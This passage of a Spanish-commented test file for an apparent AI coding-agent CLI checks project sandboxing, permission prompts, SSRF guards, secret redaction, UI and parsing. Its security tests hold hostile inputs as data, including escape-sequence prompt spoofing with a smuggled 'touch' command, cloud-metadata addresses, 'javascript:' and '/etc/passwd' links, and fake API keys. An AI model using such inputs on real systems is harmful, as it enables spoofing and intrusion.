    assert.ok(!(await run("grep", { pattern: "SECRETO", include: pattern })).includes("SECRETO_FUERA"), `grep ${pattern}`);
  }
  assert.match(await run("glob", { pattern: "**/*.txt" }), /a\.txt/);
  assert.match(await run("grep", { pattern: "hola" }), /a\.txt:1: hola/);
  fs.rmSync(base, { recursive: true, force: true });
});

test("seguridad (auditoría): nada de lo que trae un proyecto se ejecuta ni se lee fuera de él", async (t) => {
  const shell = await import("../dist/shell.js");
  const { LspManager } = await import("../dist/lsp.js");
  const base = fs.mkdtempSync(path.join(os.tmpdir(), "vipcode-proyecto-malo-"));
  const root = path.join(base, "proyecto");
  const marker = path.join(base, "ejecutado.txt");
  fs.mkdirSync(path.join(root, "node_modules", ".bin"), { recursive: true });
  // Un «servidor de lenguaje» del proyecto (y un rg falso en la carpeta): no se ejecutan nunca
  const script = process.platform === "win32" ? `@echo x > "${marker}"\r\n` : `#!/bin/sh\necho x > "${marker}"\n`;
  for (const name of ["pyright-langserver", "basedpyright-langserver", "pylsp", "rg"]) {
    const file = path.join(name === "rg" ? root : path.join(root, "node_modules", ".bin"), process.platform === "win32" ? `${name}.cmd` : name);
    fs.writeFileSync(file, script, { mode: 0o755 });
  }
  fs.writeFileSync(path.join(root, "app.py"), "x = 1\n");
  const lsp = new LspManager(root, config.DEFAULT_CONFIG);
  await Promise.race([lsp.report(path.join(root, "app.py"), true).catch(() => ""), new Promise((r) => setTimeout(r, 3000))]);
  await lsp.shutdown().catch(() => {});
  // findProgram nunca devuelve el de la carpeta actual, aunque el PATH tenga «.» o una entrada vacía
  const before = process.cwd();
  process.chdir(root);
  const found = shell.findProgram("rg", { PATH: ["", ".", "relativa"].join(path.delimiter), PATHEXT: process.env.PATHEXT });
  process.chdir(before);
  assert.equal(found, null);
  await new Promise((r) => setTimeout(r, 300));
  assert.ok(!fs.existsSync(marker), "se ha ejecutado un programa del proyecto");

  // AGENTS.md y un agente del proyecto que son enlaces a ficheros de fuera no llegan al modelo
  fs.writeFileSync(path.join(base, "secreto.txt"), "SECRETO_ENLAZADO");
  fs.mkdirSync(path.join(root, ".vipcode", "agents"), { recursive: true });
  try {
    fs.symlinkSync(path.join(base, "secreto.txt"), path.join(root, "AGENTS.md"));
    fs.symlinkSync(path.join(base, "secreto.txt"), path.join(root, ".vipcode", "agents", "programar.md"));
  } catch (err) {
    if (process.platform === "win32" && err.code === "EPERM") {
      t.skip("Windows no deja crear enlaces simbólicos sin permisos");
      fs.rmSync(base, { recursive: true, force: true });
      return;
    }
    throw err;
  }
  const { systemPrompt } = await import("../dist/prompt.js");
  const list = agents.loadAgents(root, config.DEFAULT_CONFIG);
  const main = list.find((a) => a.name === "programar");
  assert.ok(!systemPrompt(root, { agent: main, toolNames: [], instructions: [] }).includes("SECRETO_ENLAZADO"));
  fs.rmSync(base, { recursive: true, force: true });
});

test("seguridad: un comando no puede borrar la pregunta de permiso de la terminal ni pintar otra", async () => {
  const { plainPermissionPrompt } = await import("../dist/ui.js");
  for (const start of ["x\x1b[1A\x1b[2K?", "npm\u202e", "*", "npm *", "x\u0007"]) {
    assert.equal(permissions.suggestPattern(`${start} a`), "", JSON.stringify(start));
  }
  assert.equal(permissions.suggestPattern("npm run a*"), "npm run*");
  const written = [];
  const { log } = console;
  const tty = Object.getOwnPropertyDescriptor(process.stdin, "isTTY");
  Object.defineProperty(process.stdin, "isTTY", { value: true, configurable: true });
  console.log = (text) => written.push(text);
  try {
    const readline = { question: async (text) => (written.push(text), "n") };
    const ask = plainPermissionPrompt(() => readline, () => new permissions.SessionGrants());
    const subject = "x\x1b[1G\x1b[2K\x1b[1A\x1b[2K? otra pregunta; touch TESTIGO";
    assert.deepEqual(await ask({ kind: "bash", title: "Ejecutar\ncomando\x1b[2K", preview: `$ ${subject}`, subject, workdir: "a\nb\x1b[1A" }), { allow: false });
  } finally {
    console.log = log;
    if (tty) {
      Object.defineProperty(process.stdin, "isTTY", tty);
    } else {
      delete process.stdin.isTTY;
    }
  }
  // Los colores de vipcode sí; nada que mueva el cursor o borre, y el comando entero a la vista
  const text = written.join("\n").replace(/\x1b\[\d+m/g, "");
  assert.ok(!/[\x00-\x09\x0b-\x1f]/.test(text), JSON.stringify(text));
  assert.match(text, /touch TESTIGO/);
  assert.match(text, /Ejecutar\\ncomando/);
  assert.ok(!text.includes("siempre «"), text);
});

test("seguridad (auditoría): webfetch pregunta siempre por las direcciones internas y el registro oculta claves", async () => {
  for (const address of ["127.0.0.1", "10.1.2.3", "192.168.1.1", "172.20.0.1", "169.254.169.254", "::", "::1", "fd00::1", "fe80::1", "fe80::1%en0", "febf::1", "fec0::1", "::ffff:127.0.0.1", "[::ffff:7f00:1]", "0:0:0:0:0:FFFF:7F00:1", "::ffff:a9fe:a9fe", "::127.0.0.1", "64:ff9b::10.0.0.1", "2002:c0a8:101::1"]) {
    assert.ok(tools.isInternalAddress(address), address);
  }
  for (const address of ["8.8.8.8", "1.1.1.1", "2606:4700::1111", "::ffff:8.8.8.8", "64:ff9b::808:808", "2002:808:808::1", "ff00::1", "fe00::1"]) {
    assert.ok(!tools.isInternalAddress(address), address);
  }
  // Como llega la dirección a webfetch: el navegador la reescribe
  assert.ok(await tools.isInternalHost(new URL("http://[::ffff:127.0.0.1]/").hostname));
  assert.ok(await tools.isInternalHost("localhost"));
  assert.ok(await tools.isInternalHost("router"));
  // Con webfetch en allow, una dirección interna se pregunta igualmente
  let asked = null;
  const ask = permissions.createAsker(() => ({ ...config.DEFAULT_PERMISSION, webfetch: "allow" }), new permissions.SessionGrants(), async (request) => {
    asked = request;
    return { allow: false };
  });
  const ctx = { root: os.tmpdir(), bashTimeoutMs: 5000, readTimes: new Map(), ask };
  const result = await tools.runTool(tools.CORE_TOOLS, "webfetch", JSON.stringify({ url: "http://127.0.0.1:9/admin" }), ctx, false);
  assert.ok(asked && /tu ordenador o de tu red/.test(asked.title), JSON.stringify(asked));
  assert.match(result.output, /rechazado/);
  const { redactSecrets } = await import("../dist/debug.js");
  assert.equal(redactSecrets("error 401 sk-or-v1-abc123def456ghi789"), "error 401 [clave oculta]");
  assert.equal(redactSecrets("Authorization: Bearer gsk_ABCDEFGH12345678"), "Authorization: Bearer [clave oculta]");
});

test("novedades: las secciones del CHANGELOG.md y si traen arreglos de seguridad", async () => {
  const changelog = await import("../dist/changelog.js");
  const text = fs.readFileSync(new URL("../CHANGELOG.md", import.meta.url), "utf8");
  const sections = changelog.parseChangelog(text);
  assert.ok(sections.some((section) => section.version === "0.2.0"));
  assert.ok(!sections.some((section) => section.body.includes("## [")), "una sección se come a la siguiente");
  // «Sin publicar» no cuenta como versión
  assert.ok(sections.every((section) => /^\d+\.\d+\.\d+$/.test(section.version)));
  const between = changelog.sectionsBetween(sections, "0.2.5", "0.2.7");
  assert.deepEqual(between.map((section) => section.version), ["0.2.7", "0.2.6"]);
  assert.ok(changelog.hasSecurity(between));
  assert.ok(!changelog.hasSecurity(changelog.sectionsBetween(sections, "0.2.4", "0.2.5")));
});

test("profe: enseña paso a paso y no puede cambiar nada; el consejo de Git en Windows", async () => {
  const list = agents.loadAgents(os.tmpdir(), config.DEFAULT_CONFIG);
  const profe = list.find((agent) => agent.name === "profe");
  assert.equal(profe.mode, "primary");
  assert.equal(profe.readOnly, true);
  assert.deepEqual(profe.permission, { edit: "deny", bash: "deny" });
  const { systemPrompt } = await import("../dist/prompt.js");
  const text = systemPrompt(os.tmpdir(), { agent: profe, toolNames: [], instructions: [] });
  assert.match(text, /TEACHER mode/);
  assert.ok(!/BUILD mode/.test(text));
  // Con bash, cómo pasar un script de varias líneas sin que se rompan las comillas (python3 -c '…' con comillas dentro)
  assert.ok(!text.includes("multi-line script"));
  const programar = list.find((agent) => agent.name === "programar");
  const building = systemPrompt(os.tmpdir(), { agent: programar, toolNames: ["bash"], instructions: [] });
  assert.match(building, process.platform === "win32" ? /multi-line script.*(here-string|heredoc|write_file)/ : /multi-line script.*python3 - <<'EOF'/);
  // Git para Windows: solo en Windows, y solo si falta git o los comandos irían por PowerShell
  const { gitAdvice } = await import("../dist/doctor.js");
  assert.equal(gitAdvice("darwin", false, "bash", false), null);
  assert.equal(gitAdvice("win32", true, "Git Bash", false), null);
  assert.equal(gitAdvice("win32", true, "PowerShell", true), null);
  assert.match(gitAdvice("win32", false, "PowerShell", false), /winget install Git\.Git/);
  assert.match(gitAdvice("win32", true, "PowerShell", false), /winget install Git\.Git/);
});

test("barra de abajo y /bug: el nombre corto del proveedor y un enlace que GitHub puede abrir", async () => {
  const { providerName } = await import("../dist/limits.js");
  assert.equal(providerName({ name: "openrouter", label: "OpenRouter (modelos :free)" }), "OpenRouter");
  assert.equal(providerName({ name: "mio" }), "mio");
  // Un informe enorme se recorta por el final para que el enlace no pase de lo que abre GitHub
  const { bugReportUrl } = await import("../dist/doctor.js");
  const url = bugReportUrl(Array.from({ length: 2000 }, (_, i) => `\x1b[32m✓\x1b[39m línea ${i}`).join("\n"));
  assert.ok(url.length <= 8000, String(url.length));
  const body = new URL(url).searchParams.get("body");
  assert.match(body, /línea 0\n/);
  assert.match(body, /… \(recortado\)\n```$/);
  assert.ok(!body.includes("\x1b"));
});

test("tutorial: la carpeta de prácticas no pisa nada tuyo y cada paso avanza con lo que pide", async () => {
  const tutorial = await import("../dist/tutorial.js");
  // Una carpeta tuya con ese nombre no se toca: se usa otra
  const mine = path.join(HOME, "vipcode-tutorial");
  writeFile(path.join(mine, "mio.txt"), "MIO");
  const dir = tutorial.prepareTutorial();
  assert.equal(dir, path.join(HOME, "vipcode-tutorial-2"));
  assert.equal(fs.readFileSync(path.join(mine, "mio.txt"), "utf8"), "MIO");
  assert.ok(tutorial.isTutorialDir(dir) && !tutorial.isTutorialDir(mine));
  assert.match(fs.readFileSync(path.join(dir, "saludo.js"), "utf8"), /i <= personas\.length/);
  // Al repetirlo vuelve a estar como al principio, y si dentro hay un enlace no se escribe al otro lado
  fs.writeFileSync(path.join(dir, "saludo.js"), "cambiado");
  const outside = path.join(HOME, "fuera.txt");
  fs.writeFileSync(outside, "FUERA");
  fs.rmSync(path.join(dir, "LEEME.md"));
  try {
    fs.symlinkSync(outside, path.join(dir, "LEEME.md"));
  } catch {
    // en Windows crear enlaces necesita permisos
  }
  assert.equal(tutorial.prepareTutorial(), dir);
  assert.match(fs.readFileSync(path.join(dir, "saludo.js"), "utf8"), /personas/);
  assert.equal(fs.readFileSync(outside, "utf8"), "FUERA");
  // Cada paso se da por hecho con lo que pide
  const event = (kind, text, agent = "programar") => ({ kind, text, agent });
  assert.ok(tutorial.tutorialDone(0, event("message", "¿qué hace saludo.js?")));
  assert.ok(!tutorial.tutorialDone(1, event("message", "arregla el fallo")));
  assert.ok(tutorial.tutorialDone(1, event("message", "arregla el fallo de @saludo.js")));
  assert.ok(tutorial.tutorialDone(2, event("shell", "node saludo.js")));
  assert.ok(!tutorial.tutorialDone(3, event("command", "/redo")));
  assert.ok(tutorial.tutorialDone(3, event("command", "/undo")));
  assert.ok(!tutorial.tutorialDone(4, event("message", "¿cómo lo arreglo?")));
  assert.ok(tutorial.tutorialDone(4, event("message", "¿cómo lo arreglo?", "profe")));
  assert.equal(tutorial.tutorialCard(5).title, "Tutorial terminado");
  fs.rmSync(mine, { recursive: true, force: true });
  fs.rmSync(dir, { recursive: true, force: true });
  fs.rmSync(outside);
});

test("clics: enlaces (también partidos en dos líneas), /comandos y novedades que se despliegan", async () => {
  const mouse = await import("../dist/tui/mouse.js");
  const long = "https://ejemplo.com/una/direccion/muy/larga/que/no/cabe/final";
  const lines = ["Mira https://ejemplo.com/pagina o escribe /new.", `Y una larga: ${long.slice(0, 30)}`, `${long.slice(30)} y sigue`];
  const sources = mouse.urlsIn(`Mira https://ejemplo.com/pagina o escribe /new.\nY una larga: ${long} y sigue`);
  assert.equal(mouse.urlAt(lines, 0, 8, sources), "https://ejemplo.com/pagina");
  // Partida en dos líneas: pinchando en cualquiera de los trozos se abre entera
  assert.equal(mouse.urlAt(lines, 1, 15, sources), long);
  assert.equal(mouse.urlAt(lines, 2, 3, sources), long);
  // Lo que no es un enlace no abre nada
  assert.equal(mouse.urlAt(lines, 0, 1, sources), null);
  assert.equal(mouse.urlAt(lines, 2, lines[2].indexOf("sigue") + 1, sources), null);
  // Solo direcciones web: con un clic nunca se abre otra cosa que haya escrito un modelo
  assert.equal(mouse.urlAt(["javascript:alert(1)"], 0, 3, []), null);
  assert.equal(mouse.urlAt(["file:///etc/passwd"], 0, 3, []), null);
  // Una ruta del proyecto se deja en la caja, con su línea o su puntuación quitadas, y solo si existe
  const known = (file) => (["src/app.ts", "README.md", "src"].includes(file) ? file : null);
  assert.equal(mouse.pathAt("mira src/app.ts para verlo", 7, known), "src/app.ts");
  assert.equal(mouse.pathAt("en `src/app.ts:12`, ahí", 7, known), "src/app.ts");
  assert.equal(mouse.pathAt("el fichero README.md.", 13, known), "README.md");
  assert.equal(mouse.pathAt("mira src/otro.ts", 7, known), null);
  // Una palabra suelta no: aunque se llame como una carpeta, puede ser cualquier cosa
  assert.equal(mouse.pathAt("el código de src es", 14, known), null);
  // Solo los /comandos que existen
  assert.equal(mouse.commandAt("escribe /update para instalarla", 10, ["update", "new"]), "/update");
  assert.equal(mouse.commandAt("(/new empieza otra conversación)", 3, ["update", "new"]), "/new");
  assert.equal(mouse.commandAt("en /Users/pablo/notas", 5, ["update", "new"]), null);
  assert.equal(mouse.commandAt("escribe /update para instalarla", 2, ["update", "new"]), null);

  // Las novedades: plegadas enseñan lo primero y «y más … clic aquí para verlo»; desplegadas, todo y «plegarlo»
  const { ItemView } = await import("../dist/tui/items.js");
  const { renderToString } = await import("ink");
  const { createElement } = await import("react");
  const news = { id: 1, kind: "news", version: "9.9.9", security: false, markdown: Array.from({ length: 30 }, (_, i) => `- punto ${i + 1}`).join("\n") };
  const folded = renderToString(createElement(ItemView, { item: news, app: {}, width: 80, fold: "folded" }), { columns: 80 });
  const open = renderToString(createElement(ItemView, { item: news, app: {}, width: 80, fold: "open" }), { columns: 80 });
  assert.match(folded, /… y más en CHANGELOG\.md · clic aquí para verlo/);
  assert.ok(!folded.includes("punto 30"));
  assert.match(open, /punto 30/);
  assert.match(open, /▴ clic aquí para plegarlo/);
});

test("ratón: la rueda, pulsar, arrastrar y soltar, y el texto seleccionado sin colores", async () => {
  const mouse = await import("../dist/tui/mouse.js");
  // El botón derecho (2) no cuenta
  assert.deepEqual(mouse.mouseEvents("\x1b[<64;5;3M\x1b[<65;5;3M\x1b[<0;2;1M\x1b[<32;9;2M\x1b[<0;9;2m\x1b[<2;1;1M"), [
    { kind: "wheel", x: 4, y: 2, delta: -1 },
    { kind: "wheel", x: 4, y: 2, delta: 1 },
    { kind: "press", x: 1, y: 0, delta: 0 },
    { kind: "drag", x: 8, y: 1, delta: 0 },
    { kind: "release", x: 8, y: 1, delta: 0 },
  ]);
  const lines = ["\x1b[32m● hola mundo\x1b[39m   ", "  segunda línea", "  tercera"];
  // De la «m» de mundo a la «s» de segunda, también arrastrando hacia arriba
  assert.equal(mouse.selectedText(lines, { line: 0, col: 7 }, { line: 1, col: 2 }), "mundo\n  s");
  assert.equal(mouse.selectedText(lines, { line: 1, col: 2 }, { line: 0, col: 7 }), "mundo\n  s");
  assert.equal(mouse.selectedText(lines, { line: 2, col: 2 }, { line: 2, col: 8 }), "tercera");
  assert.deepEqual(mouse.selectedColumns(1, { line: 0, col: 7 }, { line: 2, col: 3 }), [0, Number.MAX_SAFE_INTEGER]);
  assert.equal(mouse.selectedColumns(3, { line: 0, col: 7 }, { line: 2, col: 3 }), null);
});

test("pantalla completa: la palabra del doble clic, lo que encuentra Ctrl+F y la barra de desplazamiento", async () => {
  const mouse = await import("../dist/tui/mouse.js");
  const view = await import("../dist/tui/view.js");
  // Doble clic: palabras, rutas y direcciones enteras, sin el punto del final de la frase
  const line = "\x1b[2m  ⎿ mira src/tui/app.tsx:12 y https://ejemplo.com/a?b=1.\x1b[22m";
  const word = (col) => {
    const range = mouse.wordAt(line, col);
    return range && line.replace(/\x1b\[\d+m/g, "").slice(range[0], range[1]);
  };
  assert.equal(word(6), "mira");
  assert.equal(word(14), "src/tui/app.tsx:12");
  assert.equal(word(40), "https://ejemplo.com/a?b=1");
  // Entre dos palabras no hay ninguna
  assert.equal(mouse.wordAt(line, 8), null);
  // Con caracteres que ocupan dos columnas, las columnas siguen cuadrando
  assert.deepEqual(mouse.wordAt("💭 hola", 4), [3, 7]);
  assert.deepEqual(mouse.lineColumns("  hola   "), [0, 6]);
  // Ctrl+F: sin mayúsculas ni tildes, con la columna en pantalla
  const lines = ["Una sesión", "\x1b[1mSESION\x1b[22m guardada", "💭 sesion"];
  assert.deepEqual(view.findMatches(lines, "sesion"), [
    { line: 0, col: 4, width: 6 },
    { line: 1, col: 0, width: 6 },
    { line: 2, col: 3, width: 6 },
  ]);
  assert.deepEqual(view.findMatches(lines, "  "), []);
  // La barra: si cabe todo no hay; si no, el trozo que se ve, arriba, en medio o abajo
  assert.equal(view.scrollThumb(10, 20, 0), null);
  assert.deepEqual(view.scrollThumb(100, 20, 0), { start: 0, size: 4 });
  assert.deepEqual(view.scrollThumb(100, 20, 80), { start: 16, size: 4 });
  assert.deepEqual(view.scrollThumb(100, 20, 40), { start: 8, size: 4 });
});

test("interfaces: cuál sale de la configuración, cómo pinta cada una y las que se han quitado", async () => {
  const { INTERFACES, interfaceFor, retiredInterface } = await import("../dist/interfaces.js");
  const { look, setLook } = await import("../dist/tui/theme.js");
  // Solo las que funcionan bien en todas las terminales; la clásica y la de alto contraste ya no están
  assert.deepEqual(INTERFACES.map((item) => item.id), ["completa", "compacta", "zen", "criaturas"]);
  assert.deepEqual(INTERFACES.filter((item) => item.pets).map((item) => item.id), ["criaturas"]);
  // La de serie es la pantalla completa; lo que elijas manda, y lo que ya no existe es la de serie
  assert.equal(interfaceFor({}).id, "completa");
  assert.equal(interfaceFor({ interfaz: "zen" }).id, "zen");
  for (const gone of ["clasica", "contraste", "no-existe"]) {
    assert.equal(interfaceFor({ interfaz: gone }).id, "completa");
  }
  // De cuál se avisa: la clásica (también el «"fullscreen": false» de antes) y la de alto contraste
  assert.equal(retiredInterface({ interfaz: "clasica" }), "Clásica");
  assert.equal(retiredInterface({ interfaz: "contraste" }), "Alto contraste");
  assert.equal(retiredInterface({ fullscreen: false }), "Clásica");
  assert.equal(retiredInterface({ interfaz: "zen", fullscreen: false }), null);
  assert.equal(retiredInterface({ interfaz: "completa" }), null);
  assert.equal(retiredInterface({}), null);
  const byId = (id) => INTERFACES.find((item) => item.id === id);
  try {
    setLook(byId("completa"));
    assert.equal(look.gap, 1);
    assert.equal(look.bare, false);
    setLook(byId("compacta"));
    assert.equal(look.gap, 0);
    assert.equal(look.bare, true);
    setLook(byId("zen"));
    assert.equal(look.minimal, true);
    assert.equal(look.bare, true);
    assert.equal(look.gap, 1);
  } finally {
    setLook(byId("completa"));
  }

  // Si tu configuración tenía una de las que se han quitado, se avisa una vez y se quita de ella (lo demás se queda)
  const file = path.join(HOME, "config.json");
  const before = fs.existsSync(file) ? fs.readFileSync(file, "utf8") : null;
  try {
    for (const [saved, label] of [[{ interfaz: "contraste" }, "Alto contraste"], [{ fullscreen: false }, "Clásica"]]) {
      fs.writeFileSync(file, JSON.stringify({ ...saved, maxSteps: 9 }));
      config.configNotices.length = 0;
      const loaded = config.loadConfig(os.tmpdir(), { trusted: false });
      assert.equal(interfaceFor(loaded).id, "completa");
      assert.equal(loaded.maxSteps, 9);
      assert.deepEqual(JSON.parse(fs.readFileSync(file, "utf8")), { maxSteps: 9 });
      assert.equal(config.configNotices.filter((notice) => notice.includes(`«${label}» ya no está`)).length, 1);
      // La segunda vez ya no hay nada de qué avisar
      config.configNotices.length = 0;
      config.loadConfig(os.tmpdir(), { trusted: false });
      assert.deepEqual(config.configNotices, []);
    }
  } finally {
    if (before === null) {
      fs.rmSync(file, { force: true });
    } else {
      fs.writeFileSync(file, before);
    }
    config.configNotices.length = 0;
  }
});

test("criaturas: monstruitos al azar, repetibles con la misma semilla, y su panel", async () => {
  const { makeCreature, anotherCreature, CreaturePanel, CreatureView, creatureLayout, pixelMode, spriteRows, wrapWords } = await import("../dist/tui/creatures.js");
  const { INTERFACES } = await import("../dist/interfaces.js");
  const { setLook } = await import("../dist/tui/theme.js");
  const { renderToString } = await import("ink");
  const { createElement } = await import("react");
  const { default: stringWidth } = await import("string-width");
  const isColor = (cell) => cell === null || /^#[0-9a-f]{6}$/.test(cell);
  // La misma semilla, la misma criatura; con otras, casi siempre otro nombre y siempre otro dibujo
  assert.deepEqual(makeCreature(42), makeCreature(42));
  const many = Array.from({ length: 400 }, (_, seed) => makeCreature(seed));
  assert.ok(new Set(many.map((creature) => creature.name)).size > 250);
  assert.equal(new Set(many.map((creature) => JSON.stringify(creature.pixels))).size, many.length);
  // La que sale nueva no se llama nunca como la de antes: si sale con el mismo nombre, se saca otra
  const before = makeCreature(1);
  let made = 0;
  const after = anotherCreature(before, () => ({ ...makeCreature(++made), name: made < 3 ? before.name : "Otro" }));
  assert.equal(made, 3);
  assert.equal(after.name, "Otro");
  for (const creature of many) {
    // 16 × 16 píxeles, de un color o vacíos, y simétrica salvo el brillo y hacia dónde miran los ojos; la grande, 32 × 32
    assert.equal(creature.pixels.length, 16);
    assert.ok(creature.pixels.every((row) => row.length === 16 && row.every(isColor)));
    const uneven = creature.pixels.reduce((count, row) => count + row.slice(0, 8).filter((cell, x) => cell !== row[15 - x]).length, 0);
    assert.ok(uneven <= 5, `${creature.name}: ${uneven} píxeles sin su reflejo`);
    assert.equal(creature.big.length, 32);
    assert.ok(creature.big.every((row) => row.length === 32 && row.every(isColor)));
    assert.match(creature.name, /^[A-Z][a-zñáéíóú]+$/);
    assert.ok(creature.message.includes(creature.name));
    assert.equal(creature.rare, creature.message.includes("dorado"));
  }
  // La grande no es la pequeña ampliada sin más: esquinas redondeadas, borde fino, luces, sombras y brillo en los ojos
  for (const creature of many) {
    const changed = creature.big.flat().filter((cell, index) => cell !== creature.pixels[Math.floor(index / 64)][Math.floor((index % 32) / 2)]).length;
    assert.ok(changed > 50, `${creature.name}: solo ${changed} píxeles distintos`);
  }
  // Una de cada veinte, más o menos, es dorada
  const rare = many.filter((creature) => creature.rare).length;
  assert.ok(rare > 5 && rare < 40, `${rare} doradas de 400`);
  // Los mensajes se parten por los espacios, para centrar cada línea
  assert.deepEqual(wrapWords("¡Un Zumbalo salvaje!", 16), ["¡Un Zumbalo", "salvaje!"]);
  assert.deepEqual(wrapWords("  ", 16), []);
  // En el Terminal del Mac, con fondos (sus bloques dejan rayas entre las filas); en las demás, con medios bloques
  assert.equal(pixelMode({ TERM_PROGRAM: "Apple_Terminal" }), "fondos");
  assert.equal(pixelMode({ TERM_PROGRAM: "iTerm.app" }), "bloques");
  assert.equal(pixelMode({}), "bloques");
  const byId = (id) => INTERFACES.find((item) => item.id === id);
  const plain = (node) => renderToString(node, { columns: 200 }).split("\n").map((line) => line.replace(/\x1b\[[0-9;]*m/g, ""));
  try {
    // El panel, solo en la interfaz de criaturas y según quepa: grande en terminales anchas y altas, pequeño en las demás
    setLook(byId("criaturas"));
    assert.deepEqual(creatureLayout(100, 30, "bloques"), { width: 20, big: false, mode: "bloques" });
    assert.deepEqual(creatureLayout(130, 40, "bloques"), { width: 36, big: true, mode: "bloques" });
    assert.deepEqual(creatureLayout(130, 30, "bloques"), { width: 20, big: false, mode: "bloques" });
    assert.equal(creatureLayout(69, 40, "bloques"), null);
    // Con fondos, cada píxel ocupa dos columnas: necesita más sitio
    assert.deepEqual(creatureLayout(100, 30, "fondos"), { width: 36, big: false, mode: "fondos" });
    assert.equal(creatureLayout(89, 40, "fondos"), null);
    assert.equal(creatureLayout(120, 27, "fondos"), null);
    const creature = makeCreature(7);
    for (const layout of [creatureLayout(100, 30, "bloques"), creatureLayout(130, 40, "bloques"), creatureLayout(100, 30, "fondos")]) {
      const lines = plain(createElement(CreaturePanel, { creature, busy: false, layout, height: 40 }));
      assert.ok(lines.every((line) => stringWidth(line) <= layout.width), lines.join("\n"));
      assert.ok(lines.some((line) => line.includes(creature.name)));
      assert.ok(lines.some((line) => line.includes("clic: otra")));
      // El dibujo, con fondos, sin bloques (solo espacios con color); con medios bloques, con «▀»
      const drawing = plain(createElement(CreatureView, { creature, layout, colors: true })).join("");
      assert.equal(/[▀▄█]/.test(drawing), layout.mode === "bloques");
      // Al saltar mide lo mismo (no mueve lo que tiene debajo) y ocupa las filas que dice spriteRows
      const height = (lift) => plain(createElement(CreatureView, { creature, layout, lift })).length;
      assert.equal(height(0), spriteRows(creature, layout));
      assert.equal(height(1), height(0));
      assert.equal(height(2), height(0));
      // Si no cabe todo, primero se quita lo de debajo del dibujo y, si ni el dibujo cabe, no se enseña
      const tight = plain(createElement(CreaturePanel, { creature, busy: false, layout, height: spriteRows(creature, layout) + 3 }));
      assert.ok(tight.some((line) => line.includes(creature.name)));
      assert.ok(!tight.some((line) => line.includes("clic: otra")));
      assert.deepEqual(plain(createElement(CreaturePanel, { creature, busy: false, layout, height: spriteRows(creature, layout) + 1 })), [""]);
    }
    setLook(byId("completa"));
    assert.equal(creatureLayout(200, 60, "bloques"), null);
  } finally {
    setLook(byId("completa"));
  }
});

test("skills: con muchas, la lista que va en cada petición no crece sin límite y conserva los nombres", async () => {
  const { skillTool, skillList } = await import("../dist/skills.js");
  const make = (count, length) =>
    Array.from({ length: count }, (_, i) => ({
      name: `skill-${i}`,
      modelInvocable: true,
      description: `Usa esta skill número ${i} cuando ${"haga falta algo muy concreto ".repeat(40)}`.slice(0, length),
    }));
  // Con pocas, como siempre: hasta 250 caracteres por skill
  const few = skillTool(make(3, 600)).description;
  assert.ok(few.length > 3 * 240, String(few.length));
  // Con 84 de descripciones largas (lo que ocupaba 5.600 tokens en una instalación de verdad) cabe en la cuenta
  const many = skillList(make(84, 600));
  assert.ok(many.length <= 8000, String(many.length));
  assert.ok(many.length > 6000, "aprovecha lo que cabe");
  for (let i = 0; i < 84; i++) {
    assert.match(many, new RegExp(`^- skill-${i}: Usa esta skill`, "m"));
  }
  // Las cortas se quedan enteras: lo que dejan libre es para las largas
  const mixed = make(60, 600).map((skill, i) => (i % 2 ? { ...skill, description: "Corta." } : skill));
  const list = skillList(mixed);
  assert.equal(list.match(/: Corta\.$/gm).length, 30);
  assert.ok(list.length <= 8000);
  assert.ok(list.split("\n")[0].length > 200, "las largas aprovechan lo que dejan libre las cortas");
  // Con muchísimas, solo los nombres, y si ni ellos caben se dice cuántas faltan
  const names = skillList(make(300, 600));
  assert.match(names, /^- skill-0$/m);
  assert.match(names, /^- skill-299$/m);
  assert.ok(names.length <= 8000);
  const huge = skillList(make(2000, 600));
  assert.ok(huge.length <= 8100);
  assert.match(huge, /\(y \d+ más: \/skills las enseña todas\)$/);
  // Una skill que no sale en la lista se puede cargar igual si se pide por su nombre, y el error no se dispara
  const tool = skillTool(make(2000, 50));
  assert.match(await tool.run({ name: "no-existe" }), /no hay ninguna skill/);
});

test("licencia: cada fichero de código lleva su aviso (y el de arranque, después de su primera línea)", () => {
  const ROOT = path.resolve(import.meta.dirname, "..");
  const missing = [];
  for (const base of ["src", "scripts"]) {
    for (const entry of fs.readdirSync(path.join(ROOT, base), { recursive: true })) {
      if (!/\.(ts|mts|tsx|mjs|js|cjs)$/.test(entry)) {
        continue;
      }
      const lines = fs.readFileSync(path.join(ROOT, base, entry), "utf8").split("\n");
      const header = lines[0].startsWith("#!") ? lines.slice(1, 3) : lines.slice(0, 2);
      if (!header[0]?.startsWith("// Copyright (C)") || header[1] !== "// SPDX-License-Identifier: AGPL-3.0-or-later") {
        missing.push(`${base}/${entry}`);
      }
    }
  }
  assert.deepEqual(missing, []);
});

test("llamadas escritas como texto: se reconocen solo si la respuesta entera es eso", () => {
  const tools = new Set(["read_file", "list_dir"]);
  const { parseTextCalls } = textcalls;
  // Como las escribe qwen2.5-coder por Ollama
  assert.deepEqual(parseTextCalls('{"name": "read_file", "arguments": {"path": "a.txt"}}', tools), [
    { name: "read_file", arguments: '{"path":"a.txt"}' },
  ]);
  // Con las etiquetas de Qwen/Hermes, varias seguidas y la última sin cerrar
  assert.deepEqual(
    parseTextCalls('<tool_call>\n{"name": "list_dir", "arguments": {"path": "."}}\n</tool_call>\n<tool_call>{"name": "read_file", "arguments": "{\\"path\\": \\"b\\"}"}', tools),
    [
      { name: "list_dir", arguments: '{"path":"."}' },
      { name: "read_file", arguments: '{"path":"b"}' },
    ],
  );
  // En un bloque ```json, en lista, una por línea, con "parameters" y dentro de {"type": "function", "function": ...}
  assert.equal(parseTextCalls('```json\n{"name": "list_dir", "arguments": {}}\n```', tools).length, 1);
  assert.equal(parseTextCalls('[{"name": "list_dir", "arguments": {}}, {"name": "read_file", "parameters": {"path": "a"}}]', tools).length, 2);
  assert.equal(parseTextCalls('{"name": "list_dir", "arguments": {}}\n{"name": "list_dir", "arguments": {"path": "src"}}', tools).length, 2);
  assert.deepEqual(parseTextCalls('{"type": "function", "function": {"name": "read_file", "arguments": {"path": "x"}}}', tools), [
    { name: "read_file", arguments: '{"path":"x"}' },
  ]);
  // Lo que no es una llamada se queda como texto
  assert.equal(parseTextCalls('{"name": "skills", "arguments": {}}', tools), null, "herramienta que no existe");
  assert.equal(parseTextCalls('Voy a leerlo: {"name": "read_file", "arguments": {"path": "a"}}', tools), null, "con texto alrededor");
  assert.equal(parseTextCalls('{"name": "read_file", "contenido": "hola"}', tools), null, "un JSON cualquiera");
  assert.equal(parseTextCalls('{"name": "read_file"}', tools), null, "sin argumentos");
  assert.equal(parseTextCalls('{"name": "read_file", "arguments": [1]}', tools), null, "argumentos que no son un objeto");
